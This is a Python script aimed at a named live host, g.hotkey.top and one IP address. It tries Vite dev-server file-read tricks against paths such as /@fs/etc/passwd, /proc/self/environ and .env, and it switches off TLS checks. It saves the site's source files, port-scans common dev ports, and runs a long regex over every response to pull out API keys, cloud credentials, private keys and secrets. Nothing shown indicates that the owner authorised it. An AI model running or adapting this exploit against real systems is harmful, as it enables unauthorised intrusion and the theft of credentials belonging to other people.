#!/usr/bin/env python3
import hashlib, http.client, json, re, socket, ssl, sys, time, urllib.request, urllib.error

BASE = "https://g.hotkey.top"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
HDRS = {
    "User-Agent": UA,
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "Origin": "https://g.hotkey.top",
    "Referer": "https://g.hotkey.top/",
    "Connection": "close",
}
DEADLINE = time.time() + 600
SPACING = 2.5

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def log(*a):
    print(*a, flush=True)

def info():
    try:
        ai = socket.getaddrinfo("g.hotkey.top", 443, proto=socket.IPPROTO_TCP)
        log("DNS g.hotkey.top ->", sorted(set(x[4][0] for x in ai)))
    except Exception as e:
        log("DNS err", repr(e))

def fetch(path, timeout=8, full=False):
    url = BASE + path
    req = urllib.request.Request(url, headers=HDRS, method="GET")
    t = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        b = r.read() if full else r.read(400000)
        code = r.status
        hd = dict(r.headers)
    except urllib.error.HTTPError as e:
        code = e.code
        try:
            hd = dict(e.headers or {})
        except Exception:
            hd = {}
        try:
            b = e.read(400000)
        except Exception:
            b = b""
    except Exception as e:
        return {"path": path, "code": 0, "dt": round(time.time() - t, 2), "err": str(e)[:160], "body": b""}
    return {"path": path, "code": code, "dt": round(time.time() - t, 2),
            "ct": hd.get("Content-Type", ""), "len": len(b),
            "sha": hashlib.sha256(b).hexdigest()[:12], "body": b, "hd": hd}

results = {}

def show(r, head=220, body_limit=2500, hdrmode=False):
    b = r.get("body", b"")
    txt = b.decode("utf-8", "replace")
    log("=== %s -> code=%s ct=%s len=%s sha=%s dt=%s %s" % (
        r["path"], r.get("code"), r.get("ct", ""), r.get("len", len(b)),
        r.get("sha", ""), r.get("dt"), r.get("err", "")))
    if hdrmode and r.get("hd"):
        for k, v in r["hd"].items():
            log("   H %s: %s" % (k, v))
    if r.get("code") == 200 and 0 < r.get("len", 0) <= body_limit:
        log(txt)
    else:
        log(txt[:head])
    log("")

def probe(path, sleep=SPACING, full=False, retry=True, **kw):
    if time.time() > DEADLINE:
        log("!! deadline reached, skip", path)
        return None
    r = fetch(path, full=full)
    if r["code"] == 0 and retry:
        log("... timeout on %s; sleep 20s and retry once" % path)
        time.sleep(20)
        r = fetch(path, full=full)
        if r["code"] != 0:
            time.sleep(SPACING)
    results[path] = r
    show(r, **kw)
    time.sleep(sleep)
    return r

def is_passwd(r):
    b = r.get("body", b"")
    return r is not None and r.get("code") == 200 and b"root:" in b and b"/bin/" in b

def port_probe(host, port, tls=False, path="/@vite/client", timeout=4):
    t = time.time()
    try:
        if tls:
            conn = http.client.HTTPSConnection(host, port, timeout=timeout, context=ctx)
        else:
            conn = http.client.HTTPConnection(host, port, timeout=timeout)
        conn.request("GET", path, headers={"Host": "g.hotkey.top", "User-Agent": UA, "Connection": "close"})
        resp = conn.getresponse()
        b = resp.read(3000)
        conn.close()
        log("PORT %s:%s%s%s -> %s ct=%s len=%s dt=%s body=%r" % (
            host, port, " TLS" if tls else "", path, resp.status, resp.getheader("Content-Type", ""),
            len(b), round(time.time() - t, 2), b[:200].decode("utf-8", "replace")))
        return resp.status, b
    except Exception as e:
        log("PORT %s:%s%s%s -> ERR %s (%s)" % (host, port, " TLS" if tls else "", path, repr(e)[:120], round(time.time() - t, 2)))
        return 0, b""

def main():
    info()
    log("#### SECTION A: core fingerprint (ordered, slow)")
    probe("/", retry=True, hdrmode=True, body_limit=1200)
    probes = [
        "/@fs/etc/passwd",
        "/@fs/etc/passwd?raw??",
        "/@fs/etc/passwd?import&raw??",
        "/@fs/etc/passwd?inline&import",
        "/@fs/etc/passwd?raw?import",
        "/@fs/etc/passwd?.svg??",
        "/@fs/etc/passwd%00",
        "/@fs//etc/passwd?raw??",
        "/@fs/etc/passwd?import&raw",
        "/@vite/client",
        "/@vite/env",
        "/package.json",
        "/vite.config.js",
        "/vite.config.ts",
        "/.env",
        "/@fs/app/.env?raw??",
        "/@fs/proc/self/environ?raw??",
        "/@fs/etc/passwd%00?raw??",
        "/@fs/../../etc/passwd?raw??",
        "/@fs/etc/passwd?x@",
    ]
    for p in probes:
        probe(p, body_limit=1800)

    hit = None
    for p, r in results.items():
        if is_passwd(r):
            hit = p
            break
    log("HIT_PASSWD=%s" % hit)

    log("#### SECTION B: full /src/main.js + imports")
    if time.time() < DEADLINE:
        r = fetch("/src/main.js", timeout=10, full=True)
        results["/src/main.js(full)"] = r
        b = r.get("body", b"")
        log("=== /src/main.js full -> code=%s len=%s sha=%s dt=%s" % (r.get("code"), r.get("len", len(b)), r.get("sha", ""), r.get("dt")))
        if r.get("code") == 200 and b:
            open("vite245539_main_head.txt", "wb").write(b[:1500000])
            txt = b.decode("utf-8", "replace")
            imports = re.findall(r"""(?:from|import)\s*['"]([^'"]+)['"]""", txt)
            dyn = re.findall(r"""import\(\s*['"]([^'"]+)['"]\s*\)""", txt)
            paths = re.findall(r"""['"](/[A-Za-z0-9_\-./]+\.(?:js|css|json|html|svg|png))['"]""", txt)
            apis = re.findall(r"""['"](/api/[A-Za-z0-9_\-/{}.:]+)['"]""", txt)
            log("IMPORTS", list(dict.fromkeys(imports))[:60])
            log("DYNIMPORTS", list(dict.fromkeys(dyn))[:60])
            log("PATHS", list(dict.fromkeys(paths))[:80])
            log("APIS", list(dict.fromkeys(apis))[:120])
            log("LEN", len(b))
        time.sleep(SPACING)

    extra = []
    if results.get("/src/main.js(full)") and results["/src/main.js(full)"].get("code") == 200:
        txt = results["/src/main.js(full)"]["body"].decode("utf-8", "replace")
        for imp in re.findall(r"""(?:from|import)\s*['"](\.[^'"]+|[^'"]*\.js)['"]""", txt):
            if imp.startswith("."):
                extra.append("/src/" + imp[2:])
    extra = list(dict.fromkeys(extra))[:8]
    if "/src/supplier-i18n.js" not in extra:
        extra = ["/src/supplier-i18n.js"] + extra
    for p in extra:
        if time.time() > DEADLINE:
            break
        r = fetch(p, timeout=10, full=True)
        results[p + "(full)"] = r
        b = r.get("body", b"")
        log("=== %s full -> code=%s ct=%s len=%s sha=%s dt=%s" % (p, r.get("code"), r.get("ct", ""), r.get("len", len(b)), r.get("sha", ""), r.get("dt")))
        fn = "vite245539_" + re.sub(r"[^A-Za-z0-9]+", "_", p) + ".txt"
        if r.get("code") == 200 and b:
            open(fn, "wb").write(b[:800000])
        log(b.decode("utf-8", "replace")[:1200])
        time.sleep(SPACING)

    log("#### SECTION C: port probes for a real Vite dev server")
    for host in ("g.hotkey.top", "205.209.110.82"):
        for port, tls in ((5173, False), (5173, True), (3000, False), (3005, False), (4173, False),
                          (8080, False), (24678, False), (8000, False)):
            if time.time() > DEADLINE:
                break
            port_probe(host, port, tls=tls, path="/@vite/client")
            time.sleep(1.0)

    log("#### SECTION D: KEY MATCHES")
    pat = re.compile(r"(sk-ant-[a-zA-Z0-9_-]{10,}|sk-proj-[A-Za-z0-9_-]{10,}|sk-[A-Za-z0-9_-]{20,}|AIza[0-9A-Za-z_-]{20,}|AQ\.Ab8[A-Za-z0-9_-]{10,}|GOCSPX-[A-Za-z0-9_-]{10,}|xai-[A-Za-z0-9]{10,}|sk-or-v1-[a-f0-9]{20,}|vck_[A-Za-z0-9_]{10,}|vcp_[A-Za-z0-9_]{10,}|vks_[A-Za-z0-9_-]{8,}|JQQJ99[A-Za-z0-9]{10,}|AKIA[0-9A-Z]{16}|ABSK[A-Za-z0-9+/=]{10,}|refresh_token[\"']?\s*[:=]\s*[\"']?[A-Za-z0-9_/.-]{20,}|1//[0-9A-Za-z_-]{20,}|private_key[\"']?\s*:|BEGIN [A-Z ]*PRIVATE KEY|DATABASE_URL|JWT_SECRET|SECRET_KEY|client_secret|BGG_WEBHOOK[A-Z_]*)")
    for p, r in results.items():
        b = r.get("body", b"")
        if r.get("code") == 200 and b:
            txt = b.decode("utf-8", "replace")
            found = pat.findall(txt)
            if found:
                uniq = list(dict.fromkeys(found))[:60]
                log("MATCH", p, "->", uniq)

    log("DONE probes=%d" % len(results))

main()
